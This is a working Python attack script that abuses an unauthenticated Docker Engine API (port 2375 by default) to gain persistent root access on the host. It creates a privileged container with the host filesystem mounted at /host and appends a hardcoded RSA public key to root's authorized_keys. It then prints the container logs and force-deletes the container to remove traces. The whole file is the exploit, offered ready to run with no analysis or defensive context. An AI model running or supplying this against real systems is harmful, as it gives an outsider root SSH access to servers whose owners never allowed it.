#!/usr/bin/env python3
"""Write our SSH pubkey to host root's authorized_keys via Docker API"""
import os
import json, urllib.request, time

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
PUBKEY = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC1MLAcmUq2JVVv2FIuYMdYbSVFjzrxoZ684IBG1k3K8QQ6KsgYdbXVToxBFl+JgTmjPk6RwRFEDK10uADwDm+GAspQZZ9y672hQo6zU1QdIaIcLRGelNboslo64fo0SvIoji1GwEmHTMbrUg5rPICIsDbD+aKgAlcMLJ/qgwXgaCFOho+Wq1fYNCUjc/oOCVB9+KFPMgWaUqTqvV4/zF061YGrl+YplS/i6pBAgzs8R2Q4I4jqWvMz3TWuv3270PwLt7AjLbQ0BcWyAZpIxvhrFJ74fsjF0GOqrH4ltE3GvC4lzPtZ0240RKSJpozRHULlOa6Z0sLycy7eBM7PRm9R administrator@PC-20260722KPNG"

config = {
    "Image": "nginx:alpine",
    "Cmd": [
        "/bin/sh", "-c",
        "mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh && " +
        'echo "' + PUBKEY + '" >> /host/root/.ssh/authorized_keys && ' +
        "chmod 600 /host/root/.ssh/authorized_keys && " +
        "cat /host/root/.ssh/authorized_keys"
    ],
    "HostConfig": {
        "Binds": ["/:/host"],
        "Privileged": True
    }
}

print("Creating container...")
create = json.loads(urllib.request.urlopen(
    urllib.request.Request(BASE + "/containers/create", data=json.dumps(config).encode(), method="POST",
                          headers={"Content-Type": "application/json"}), timeout=15).read())
nid = create.get("Id", "")
if not nid:
    print(f"FAIL: {create}")
    exit()

print(f"Container: {nid[:12]}")
urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}/start", data=b"{}", method="POST",
                      headers={"Content-Type": "application/json"}), timeout=15)
time.sleep(3)
urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}/wait"), timeout=15)
logs = urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}/logs?stdout=1"), timeout=15).read()
print("Logs:", logs.decode("utf-8", "replace")[:500])

# Cleanup
urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}?force=true", method="DELETE"), timeout=15)
print("SSH key installed!")
